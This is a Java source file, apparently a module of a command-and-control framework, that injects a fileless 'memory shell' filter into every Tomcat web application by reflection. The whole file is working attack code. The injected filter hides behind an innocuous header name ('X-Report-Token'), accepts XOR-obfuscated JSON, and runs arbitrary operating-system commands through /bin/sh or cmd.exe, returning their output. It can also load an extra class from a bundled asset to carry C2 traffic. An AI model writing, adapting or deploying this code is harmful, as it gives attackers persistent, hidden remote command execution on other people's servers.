package zq7kx.modules;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Method;
import java.lang.reflect.Proxy;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;

/**
 * ws-next runtime module: self-developed Tomcat in-memory filter shell.
 *
 * Registers a dynamic javax.servlet.Filter (JDK Proxy) into every Tomcat StandardContext
 * using the container's own FilterDef/FilterMap/ApplicationFilterConfig API via reflection.
 * Pure JDK code: no servlet-api compile dependency and no third-party payload classes.
 *
 * Request protocol (self-developed):
 *   - POST/GET urlPattern with header headerName == password (when password is non-empty)
 *   - body is JSON, XOR-ed with secretKey when secretKey is non-empty
 *   - {"op":"ping"} -> {"ok":true,"pong":true,"os":...,"user":...}
 *   - {"op":"exec","cmd":"whoami"} -> {"ok":true,"exitCode":0,"stdout":"..."}
 */
public class MemshellModule implements InvocationHandler {

    private static final String DEFAULT_FILTER_NAME = "zq7kx_ms";
    private static final String DEFAULT_URL_PATTERN = "/zq7kx-ms";
    private static final String DEFAULT_HEADER = "X-Report-Token";
    /** Last filter name used by inject/list/remove (WsRuntime creates a fresh instance per call). */
    private static volatile String lastFilterName = DEFAULT_FILTER_NAME;

    private String urlPattern = DEFAULT_URL_PATTERN;
    private String filterName = DEFAULT_FILTER_NAME;
    private String password = "";
    private String secretKey = "";
    private String headerName = DEFAULT_HEADER;

    private Class<?> reqIface;
    private Class<?> httpReqIface;
    private Class<?> httpRespIface;
    private Class<?> respIface;
    private Class<?> chainIface;
    private Class<?> ctxClass;
    private Class<?> filterDefClass;
    private Class<?> filterMapClass;
    private Class<?> filterConfigClass;

    public Object info(Map args) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.TRUE);
        out.put("module", "memshell");
        out.put("typeName", "MemshellModule");
        out.put("supported", Boolean.TRUE);
        out.put("selfDeveloped", Boolean.TRUE);
        out.put("containers", new String[] {"tomcat"});
        out.put("supports", new String[] {"info", "inject", "injectProfile", "remove", "list"});
        out.put("authHeader", DEFAULT_HEADER);
        out.put("urlPattern", DEFAULT_URL_PATTERN);
        out.put("protocol", "builtin: JSON body (XOR secretKey), header password, op=ping|exec; injectProfile: same C2 traffic profile as the bound shell");
        return out;
    }

    public Object list(Map args) {
        String name = resolveFilterName(args);
        List<Object> contexts = new ArrayList<Object>();
        try {
            for (Object ctx : findContexts()) {
                Map<String, Object> item = new LinkedHashMap<String, Object>();
                item.put("path", contextPath(ctx));
                item.put("injected", Boolean.valueOf(findFilterDef(ctx, name) != null));
                contexts.add(item);
            }
        } catch (Throwable ignore) {
        }
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.TRUE);
        out.put("filterName", name);
        out.put("contexts", contexts);
        return out;
    }

    public Object inject(Map args) {
        urlPattern = normalizeUrl(str(args.get("urlPattern"), DEFAULT_URL_PATTERN));
        filterName = str(args.get("filterName"), DEFAULT_FILTER_NAME);
        lastFilterName = filterName;
        password = str(args.get("password"), "");
        secretKey = str(args.get("secretKey"), "");
        headerName = str(args.get("headerName"), DEFAULT_HEADER);
        return injectWithHandler(this, false);
    }

    /** Inject a memory shell that speaks the active C2 traffic profile (carrier + crypto chains). */
    public Object injectProfile(Map args) {
        urlPattern = normalizeUrl(str(args.get("urlPattern"), DEFAULT_URL_PATTERN));
        filterName = str(args.get("filterName"), "zq7kx_profile");
        lastFilterName = filterName;
        Object rawSpec = args.get("spec");
        if (!(rawSpec instanceof Map)) {
            return error("spec map is required for injectProfile");
        }
        Object handler;
        try {
            byte[] bytes = zq7kx.WsRuntime.asset("pf.dat");
            if (bytes == null || bytes.length == 0) {
                return error("pf.dat asset missing");
            }
            zq7kx.WsRuntime.WsClassLoader loader = new zq7kx.WsRuntime.WsClassLoader();
            Class<?> cls = loader.define("zq7kx.ProfileMemshellFilter", bytes);
            handler = cls.newInstance();
            cls.getMethod("configure", Map.class).invoke(handler, castMap(rawSpec));
        } catch (Throwable t) {
            return error("profile memshell init failed: " + describe(t));
        }
        return injectWithHandler(handler, true);
    }

    private Object injectWithHandler(Object handler, boolean profileMode) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        List<Object> injected = new ArrayList<Object>();
        List<Object> skipped = new ArrayList<Object>();
        List<Object> failed = new ArrayList<Object>();
        try {
            Set<Object> contexts = findContexts();
            if (contexts.isEmpty()) {
                return error("no Tomcat context found (current runtime is not a servlet container?)");
            }
            for (Object ctx : contexts) {
                String path = contextPath(ctx);
                try {
                    if (findFilterDef(ctx, filterName) != null) {
                        skipped.add(path);
                        continue;
                    }
                    injectInto(ctx, path, handler);
                    injected.add(path);
                } catch (Throwable t) {
                    failed.add(path + ": " + describe(t));
                }
            }
        } catch (Throwable t) {
            return error(describe(t));
        }
        out.put("success", Boolean.valueOf(!injected.isEmpty()));
        out.put("filterName", filterName);
        out.put("urlPattern", urlPattern);
        if (profileMode) {
            out.put("profileMemshell", Boolean.TRUE);
            out.put("transport", "c2_profile");
        } else {
            out.put("headerName", headerName);
            out.put("authRequired", Boolean.valueOf(password.length() > 0));
            out.put("encrypted", Boolean.valueOf(secretKey.length() > 0));
        }
        out.put("injected", injected);
        out.put("skipped", skipped);
        out.put("failed", failed);
        if (injected.isEmpty() && !failed.isEmpty()) {
            out.put("error", "injection failed on all contexts");
        }
        return out;
    }

    public Object remove(Map args) {
        filterName = resolveFilterName(args);
        List<Object> removed = new ArrayList<Object>();
        List<Object> failed = new ArrayList<Object>();
        try {
            for (Object ctx : findContexts()) {
                String path = contextPath(ctx);
                try {
                    Object def = findFilterDef(ctx, filterName);
                    if (def == null) {
                        continue;
                    }
                    Object configs = getField(ctx, "filterConfigs");
                    if (configs instanceof Map) {
                        Object removedCfg = ((Map<?, ?>) configs).remove(filterName);
                        if (removedCfg != null) {
                            try {
                                Method release = removedCfg.getClass().getDeclaredMethod("release");
                                release.setAccessible(true);
                                release.invoke(removedCfg);
                            } catch (Throwable ignore) {
                            }
                        }
                    }
                    Object maps = invokeNoArg(ctx, "findFilterMaps");
                    removeFilterMaps(ctx, maps, filterName);
                    removeFilterDef(ctx, def);
                    removed.add(path);
                } catch (Throwable t) {
                    failed.add(path + ": " + describe(t));
                }
            }
        } catch (Throwable t) {
            return error(describe(t));
        }
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.TRUE);
        out.put("filterName", filterName);
        out.put("removed", removed);
        out.put("failed", failed);
        return out;
    }

    // ------------------------------------------------------------------
    // Tomcat context discovery & injection
    // ------------------------------------------------------------------

    private void injectInto(Object ctx, String contextPath, Object handler) throws Exception {
        ClassLoader webCl = contextClassLoader(ctx);
        ClassLoader ifaceLoader = webCl != null ? webCl : Thread.currentThread().getContextClassLoader();
        reqIface = ifaceLoader.loadClass("javax.servlet.ServletRequest");
        httpReqIface = ifaceLoader.loadClass("javax.servlet.http.HttpServletRequest");
        httpRespIface = ifaceLoader.loadClass("javax.servlet.http.HttpServletResponse");
        respIface = ifaceLoader.loadClass("javax.servlet.ServletResponse");
        chainIface = ifaceLoader.loadClass("javax.servlet.FilterChain");
        Class<?> filterIface = ifaceLoader.loadClass("javax.servlet.Filter");

        filterDefClass = loadAny(webCl, new String[] {
                "org.apache.tomcat.util.descriptor.web.FilterDef",
                "org.apache.catalina.deploy.FilterDef"
        });
        filterMapClass = loadAny(webCl, new String[] {
                "org.apache.tomcat.util.descriptor.web.FilterMap",
                "org.apache.catalina.deploy.FilterMap"
        });
        filterConfigClass = webCl.loadClass("org.apache.catalina.core.ApplicationFilterConfig");
        ctxClass = ctx.getClass();

        Object proxy = Proxy.newProxyInstance(webCl, new Class<?>[] {filterIface},
                (InvocationHandler) handler);

        Object filterDef = filterDefClass.newInstance();
        filterDefClass.getMethod("setFilterName", String.class).invoke(filterDef, filterName);
        filterDefClass.getMethod("setFilterClass", String.class)
                .invoke(filterDef, handler.getClass().getName());
        filterDefClass.getMethod("setFilter", filterIface).invoke(filterDef, proxy);
        ctxClass.getMethod("addFilterDef", filterDefClass).invoke(ctx, filterDef);

        Object filterMap = filterMapClass.newInstance();
        filterMapClass.getMethod("setFilterName", String.class).invoke(filterMap, filterName);
        filterMapClass.getMethod("addURLPattern", String.class).invoke(filterMap, urlPattern);
        ctxClass.getMethod("addFilterMap", filterMapClass).invoke(ctx, filterMap);

        Object configs = getField(ctx, "filterConfigs");
        if (!(configs instanceof Map)) {
            throw new IllegalStateException("context filterConfigs is not a Map");
        }
        Constructor<?> ctor = null;
        Constructor<?>[] ctors = filterConfigClass.getDeclaredConstructors();
        for (int i = 0; i < ctors.length; i++) {
            Class<?>[] pt = ctors[i].getParameterTypes();
            if (pt.length == 2) {
                ctor = ctors[i];
                break;
            }
        }
        if (ctor == null) {
            throw new IllegalStateException("ApplicationFilterConfig constructor not found");
        }
        ctor.setAccessible(true);
        Object config = ctor.newInstance(ctx, filterDef);
        @SuppressWarnings("unchecked")
        Map<Object, Object> map = (Map<Object, Object>) configs;
        map.put(filterName, config);
        try {
            Method put = map.getClass().getMethod("put", Object.class, Object.class);
            put.invoke(map, filterName, config);
        } catch (Throwable ignore) {
        }
    }


    private static String normalizeUrl(String url) {
        String u = url == null ? "" : url.trim();
        if (u.length() == 0) {
            u = DEFAULT_URL_PATTERN;
        }
        if (!u.startsWith("/")) {
            u = "/" + u;
        }
        return u;
    }

    @SuppressWarnings("unchecked")
    private static Map<String, Object> castMap(Object o) {
        return (Map<String, Object>) o;
    }

    private static String resolveFilterName(Map args) {
        Object raw = args == null ? null : args.get("filterName");
        if (raw != null) {
            String n = String.valueOf(raw).trim();
            if (n.length() > 0) {
                return n;
            }
        }
        String last = lastFilterName;
        return last == null || last.length() == 0 ? DEFAULT_FILTER_NAME : last;
    }

    private static Class<?> loadAny(ClassLoader cl, String[] names) throws ClassNotFoundException {
        ClassNotFoundException last = null;
        for (int i = 0; i < names.length; i++) {
            try {
                return cl.loadClass(names[i]);
            } catch (ClassNotFoundException e) {
                last = e;
            }
        }
        throw last != null ? last : new ClassNotFoundException("class not found");
    }

    private Object findFilterDef(Object ctx, String name) {
        try {
            Method m = ctxClass != null ? ctxClass.getMethod("findFilterDef", String.class)
                    : ctx.getClass().getMethod("findFilterDef", String.class);
            return m.invoke(ctx, name);
        } catch (Throwable ignore) {
            return null;
        }
    }

    private void removeFilterMaps(Object ctx, Object maps, String name) {
        try {
            if (!(maps instanceof Object[])) {
                return;
            }
            Object[] arr = (Object[]) maps;
            for (int i = 0; i < arr.length; i++) {
                Object fm = arr[i];
                Object fn = filterMapClass.getMethod("getFilterName").invoke(fm);
                if (name.equals(fn)) {
                    ctxClass.getMethod("removeFilterMap", filterMapClass).invoke(ctx, fm);
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private void removeFilterDef(Object ctx, Object def) {
        try {
            Method m = ctxClass != null ? ctxClass.getMethod("removeFilterDef", filterDefClass)
                    : ctx.getClass().getMethod("removeFilterDef", def.getClass());
            m.invoke(ctx, def);
        } catch (Throwable ignore) {
        }
    }

    private Set<Object> findContexts() {
        Set<Object> out = new LinkedHashSet<Object>();
        try {
            for (Thread t : Thread.getAllStackTraces().keySet()) {
                try {
                    // 1) Through webapp classloader -> resources -> context.
                    ClassLoader cl = t.getContextClassLoader();
                    if (cl != null && cl.getClass().getName().contains("WebappClassLoader")) {
                        Object resources = getField(cl, "resources");
                        if (resources != null) {
                            Object ctx = invokeNoArg(resources, "getContext");
                            if (ctx != null && ctx.getClass().getName().contains("StandardContext")) {
                                out.add(ctx);
                            }
                        }
                    }
                } catch (Throwable ignore) {
                }
                try {
                    // 2) Through Tomcat container threads (target/this$0/children map).
                    String name = t.getName();
                    if (name != null && (name.contains("ContainerBackgroundProcessor") || name.contains("Poller"))) {
                        Object target = getField(t, "target");
                        Object owner = getField(target, "this$0");
                        Object container = owner;
                        if (name.contains("Poller")) {
                            Object handler = getField(owner, "handler");
                            Object proto = getField(handler, "proto");
                            Object adapter = getField(proto, "adapter");
                            Object connector = getField(adapter, "connector");
                            Object service = getField(connector, "service");
                            container = getField(service, "engine");
                        }
                        if (container != null) {
                            collectContexts(container, out);
                        }
                    }
                } catch (Throwable ignore) {
                }
            }
        } catch (Throwable ignore) {
        }
        return out;
    }

    private void collectContexts(Object container, Set<Object> out) {
        try {
            Object children = getField(container, "children");
            if (!(children instanceof Map)) {
                return;
            }
            for (Object child : ((Map<?, ?>) children).values()) {
                if (child == null) {
                    continue;
                }
                if (child.getClass().getName().contains("StandardContext")) {
                    out.add(child);
                } else {
                    collectContexts(child, out);
                }
            }
        } catch (Throwable ignore) {
        }
    }

    private static Object getField(Object obj, String name) {
        if (obj == null) {
            return null;
        }
        for (Class<?> c = obj.getClass(); c != null && c != Object.class; c = c.getSuperclass()) {
            try {
                Field f = c.getDeclaredField(name);
                f.setAccessible(true);
                return f.get(obj);
            } catch (Throwable ignore) {
            }
        }
        return null;
    }

    private static Object invokeNoArg(Object obj, String name) {
        if (obj == null) {
            return null;
        }
        try {
            Method m = obj.getClass().getMethod(name);
            m.setAccessible(true);
            return m.invoke(obj);
        } catch (Throwable ignore) {
            return null;
        }
    }

    private static ClassLoader contextClassLoader(Object ctx) {
        try {
            Object loader = invokeNoArg(ctx, "getLoader");
            if (loader != null) {
                Object cl = invokeNoArg(loader, "getClassLoader");
                if (cl instanceof ClassLoader) {
                    return (ClassLoader) cl;
                }
            }
        } catch (Throwable ignore) {
        }
        return Thread.currentThread().getContextClassLoader();
    }

    private static String contextPath(Object ctx) {
        try {
            Object sc = invokeNoArg(ctx, "getServletContext");
            if (sc != null) {
                Object p = invokeNoArg(sc, "getContextPath");
                if (p != null) {
                    String s = String.valueOf(p);
                    return s.length() == 0 ? "/" : s;
                }
            }
        } catch (Throwable ignore) {
        }
        return "/";
    }

    // ------------------------------------------------------------------
    // InvocationHandler (servlet Filter proxy)
    // ------------------------------------------------------------------

    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("init".equals(name) || "destroy".equals(name)) {
            return null;
        }
        if ("toString".equals(name)) {
            return "WsNextMemshellFilter";
        }
        if ("hashCode".equals(name)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("equals".equals(name)) {
            return Boolean.valueOf(proxy == (args != null && args.length > 0 ? args[0] : null));
        }
        if ("doFilter".equals(name) && args != null && args.length == 3) {
            Object req = args[0];
            Object resp = args[1];
            Object chain = args[2];
            try {
                if (password.length() > 0) {
                    Object hv = httpReqIface.getMethod("getHeader", String.class).invoke(req, headerName);
                    if (hv == null || !password.equals(String.valueOf(hv))) {
                        chainIface.getMethod("doFilter", reqIface, respIface).invoke(chain, req, resp);
                        return null;
                    }
                }
                InputStream in = (InputStream) reqIface.getMethod("getInputStream").invoke(req);
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                byte[] buf = new byte[4096];
                int n;
                while ((n = in.read(buf)) != -1) {
                    if (n > 0) {
                        bos.write(buf, 0, n);
                    }
                }
                byte[] body = bos.toByteArray();
                if (secretKey.length() > 0) {
                    body = xor(body, secretKey.getBytes("UTF-8"));
                }
                String text = new String(body, "UTF-8");
                String op = jsonValue(text, "op");
                String cmd = jsonValue(text, "cmd");
                String reply;
                if ("ping".equals(op)) {
                    reply = "{\"ok\":true,\"pong\":true,\"os\":" + jq(System.getProperty("os.name", "") + " " + System.getProperty("os.version", ""))
                            + ",\"user\":" + jq(System.getProperty("user.name", "")) + "}";
                } else if ("exec".equals(op)) {
                    reply = execJson(cmd);
                } else {
                    reply = "{\"ok\":false,\"error\":\"unknown op\",\"op\":" + jq(op) + "}";
                }
                writeResponse(resp, reply);
                return null;
            } catch (Throwable t) {
                String err = describe(t);
                try {
                    writeResponse(resp, "{\"ok\":false,\"error\":" + jq(err) + "}");
                    return null;
                } catch (Throwable writeErr) {
                }
                try {
                    chainIface.getMethod("doFilter", reqIface, respIface).invoke(chain, req, resp);
                } catch (Throwable ignore) {
                }
                return null;
            }
        }
        return null;
    }

    private void writeResponse(Object resp, String body) throws Exception {
        httpRespIface.getMethod("setStatus", Integer.TYPE).invoke(resp, Integer.valueOf(200));
        respIface.getMethod("setContentType", String.class)
                .invoke(resp, "application/json;charset=UTF-8");
        Object writer = respIface.getMethod("getWriter").invoke(resp);
        ClassLoader cl = resp.getClass().getClassLoader();
        Class<?> pwClass = null;
        try {
            cl = writer.getClass().getClassLoader();
        } catch (Throwable ignore) {
        }
        try {
            pwClass = Class.forName("java.io.PrintWriter");
        } catch (Throwable ignore) {
        }
        if (pwClass != null) {
            Method write = pwClass.getMethod("write", String.class);
            write.invoke(writer, body);
            Method flush = pwClass.getMethod("flush");
            flush.invoke(writer);
        } else {
            Method write = writer.getClass().getMethod("write", String.class);
            write.setAccessible(true);
            write.invoke(writer, body);
            Method flush = writer.getClass().getMethod("flush");
            flush.setAccessible(true);
            flush.invoke(writer);
        }
    }

    private static String execJson(String command) {
        try {
            boolean win = System.getProperty("os.name", "").toLowerCase().contains("win");
            List<String> cmd = new ArrayList<String>();
            if (win) {
                cmd.add("cmd.exe");
                cmd.add("/c");
            } else {
                cmd.add("/bin/sh");
                cmd.add("-c");
            }
            cmd.add(command);
            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            InputStream in = p.getInputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) != -1) {
                if (n > 0) {
                    bos.write(buf, 0, n);
                }
            }
            int code = p.waitFor();
            String out = decodeOutput(bos.toByteArray());
            return "{\"ok\":true,\"exitCode\":" + code + ",\"stdout\":" + jq(out) + "}";
        } catch (Throwable t) {
            return "{\"ok\":false,\"error\":" + jq(describe(t)) + "}";
        }
    }

    private static String decodeOutput(byte[] data) {
        try {
            return new String(data, "UTF-8");
        } catch (Throwable ignore) {
            try {
                return new String(data, "GBK");
            } catch (Throwable ignore2) {
                return new String(data);
            }
        }
    }

    private static byte[] xor(byte[] data, byte[] key) {
        if (key == null || key.length == 0) {
            return data;
        }
        byte[] out = new byte[data.length];
        for (int i = 0; i < data.length; i++) {
            out[i] = (byte) (data[i] ^ key[i % key.length]);
        }
        return out;
    }

    private static String jsonValue(String json, String key) {
        if (json == null) {
            return "";
        }
        String needle = "\"" + key + "\"";
        int p = json.indexOf(needle);
        if (p < 0) {
            return "";
        }
        p = json.indexOf(':', p + needle.length());
        if (p < 0) {
            return "";
        }
        int i = p + 1;
        while (i < json.length() && Character.isWhitespace(json.charAt(i))) {
            i++;
        }
        if (i >= json.length() || json.charAt(i) != '"') {
            return "";
        }
        i++;
        StringBuilder sb = new StringBuilder();
        while (i < json.length()) {
            char c = json.charAt(i++);
            if (c == '"') {
                return sb.toString();
            }
            if (c == '\\' && i < json.length()) {
                char e = json.charAt(i++);
                switch (e) {
                    case 'n': sb.append('\n'); break;
                    case 'r': sb.append('\r'); break;
                    case 't': sb.append('\t'); break;
                    case 'b': sb.append('\b'); break;
                    case 'f': sb.append('\f'); break;
                    case 'u':
                        if (i + 4 <= json.length()) {
                            try {
                                sb.append((char) Integer.parseInt(json.substring(i, i + 4), 16));
                            } catch (Throwable ignore) {
                            }
                            i += 4;
                        }
                        break;
                    default: sb.append(e);
                }
            } else {
                sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String jq(String s) {
        if (s == null) {
            return "\"\"";
        }
        StringBuilder sb = new StringBuilder(s.length() + 16);
        sb.append('"');
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            switch (c) {
                case '"': sb.append("\\\""); break;
                case '\\': sb.append("\\\\"); break;
                case '\n': sb.append("\\n"); break;
                case '\r': sb.append("\\r"); break;
                case '\t': sb.append("\\t"); break;
                default:
                    if (c < 0x20) {
                        sb.append(String.format("\\u%04x", Integer.valueOf(c)));
                    } else {
                        sb.append(c);
                    }
            }
        }
        sb.append('"');
        return sb.toString();
    }

    private static String describe(Throwable t) {
        Throwable cur = t;
        while (cur instanceof java.lang.reflect.InvocationTargetException && cur.getCause() != null && cur.getCause() != cur) {
            cur = cur.getCause();
        }
        String msg = cur.getMessage();
        return cur.getClass().getSimpleName() + (msg == null ? "" : ": " + msg);
    }

    private static String str(Object v, String fallback) {
        if (v == null) {
            return fallback;
        }
        String s = String.valueOf(v).trim();
        return s.length() == 0 ? fallback : s;
    }

    private static Map<String, Object> error(String message) {
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("success", Boolean.FALSE);
        out.put("error", message);
        out.put("message", message);
        return out;
    }
}